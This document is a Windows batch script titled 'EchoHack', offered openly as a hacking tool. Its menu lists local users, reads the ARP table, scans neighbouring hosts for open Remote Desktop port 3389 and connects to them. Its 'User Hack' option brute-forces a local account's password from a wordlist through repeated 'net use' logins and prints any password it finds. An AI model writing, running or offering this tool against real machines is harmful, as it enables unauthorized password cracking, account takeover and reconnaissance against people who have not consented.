@echo off
title EchoHack
Hackertool - BY owel
setlocal enabledelayedexpansion
chcp 65001 >nul
:start
cls
set error=-
color 2
set user=""
set wordlist=""

:menu
cls
echo ====================================
cls
echo ██╗  ██╗ █████╗  ██████╗██╗  ██╗███████╗██████╗
echo ██║  ██║██╔══██╗██╔════╝██║ ██╔╝██╔════╝██╔══██╗
echo ███████║███████║██║     █████╔╝ █████╗  ██████╔╝
echo ██╔══██║██╔══██║██║     ██╔═██╗ ██╔══╝  ██╔══██╗
echo ██║  ██║██║  ██║╚██████╗██║  ██╗███████╗██║  ██║
echo ╚═╝  ╚═╝╚═╝  ╚═╝ ╚═════╝╚═╝  ╚═╝╚══════╝╚═╝  ╚═╝
echo.
echo ████████╗ ██████╗  ██████╗ ██╗
echo ╚══██╔══╝██╔═══██╗██╔═══██╗██║
echo    ██║   ██║   ██║██║   ██║██║
echo    ██║   ██║   ██║██║   ██║██║
echo    ██║   ╚██████╔╝╚██████╔╝███████╗
echo    ╚═╝    ╚═════╝  ╚═════╝ ╚══════╝

pause          
echo ====================================
echo.
echo 1 - User Scan
echo 2 - IP Scan
echo 3 - Remote Desktop Scan
echo 4 - User Hack
echo 5 - close
echo.
set /p auswahl=Hacks:

if "%auswahl%"=="1" goto users
if "%auswahl%"=="2" goto ipscan
if "%auswahl%"=="3" goto rdp
if "%auswahl%"=="4" goto placeholder
if "%auswahl%"=="5" exit
goto menu


:: ===== USER SCAN =====
:users
cls
echo ===== BENUTZER =====
echo.
net user
echo.
pause
goto menu


:: ===== IP SCAN =====
:ipscan
cls
echo ===== IP SCAN =====
echo.
arp -a
echo.
pause
goto menu


:: ===== REMOTE DESKTOP SCAN =====
:rdp
cls
echo ===== REMOTE DESKTOP SCAN =====
echo Search for computers with port 3389 open...
echo.

for /f "tokens=1" %%a in ('arp -a ^| findstr "."') do (

powershell -Command "if((Test-NetConnection %%a -Port 3389 -WarningAction SilentlyContinue).TcpTestSucceeded){exit 0}else{exit 1}"

if !errorlevel! == 0 (
echo Remote Desktop gefunden: %%a
echo Verbinde...
start mstsc /v:%%a
goto menu
)

)

echo No Remote Desktop hosts found.
pause
goto menu


:: ===== PLATZHALTER =====
:placeholder
cls
set /a count=1
echo.
echo.
echo [TARGET USER]
set /p user=">> "
echo.
echo [PASSWORD LIST]
set /p wordlist=">> "
if not exist "%wordlist%" echo. && echo [91m[%error%][0m [97mFile not found[0m && pause >nul && goto start
net user %user% >nul 2>&1
if /I "%errorlevel%" NEQ "0" (
  echo.
  echo [91m[%error%][0m [97mUser doesn't exist[0m
  pause >nul
  goto start
)
net use \\127.0.0.1 /d /y >nul 2>&1
echo.
for /f "tokens=*" %%a in (%wordlist%) do (
  set pass=%%a
  call :varset
)
echo.
echo [91m[%error%][0m [97mPassword not found[0m
pause >nul
goto start

:success
echo.
echo [92m[+][0m [97mPassword found: %pass%[0m
net use \\127.0.0.1 /d /y >nul 2>&1
set user=
set pass=
echo.
pause >nul
goto start

:varset
net use \\127.0.0.1 /user:%user% %pass% 2>&1 | find "System error 1331" >nul
echo [ATTEMPT %count%] [%pass%]
set /a count=%count%+1
if /I "%errorlevel%" EQU "0" goto success
net use | find "\\127.0.0.1" >nul
if /I "%errorlevel%" EQU "0" goto success 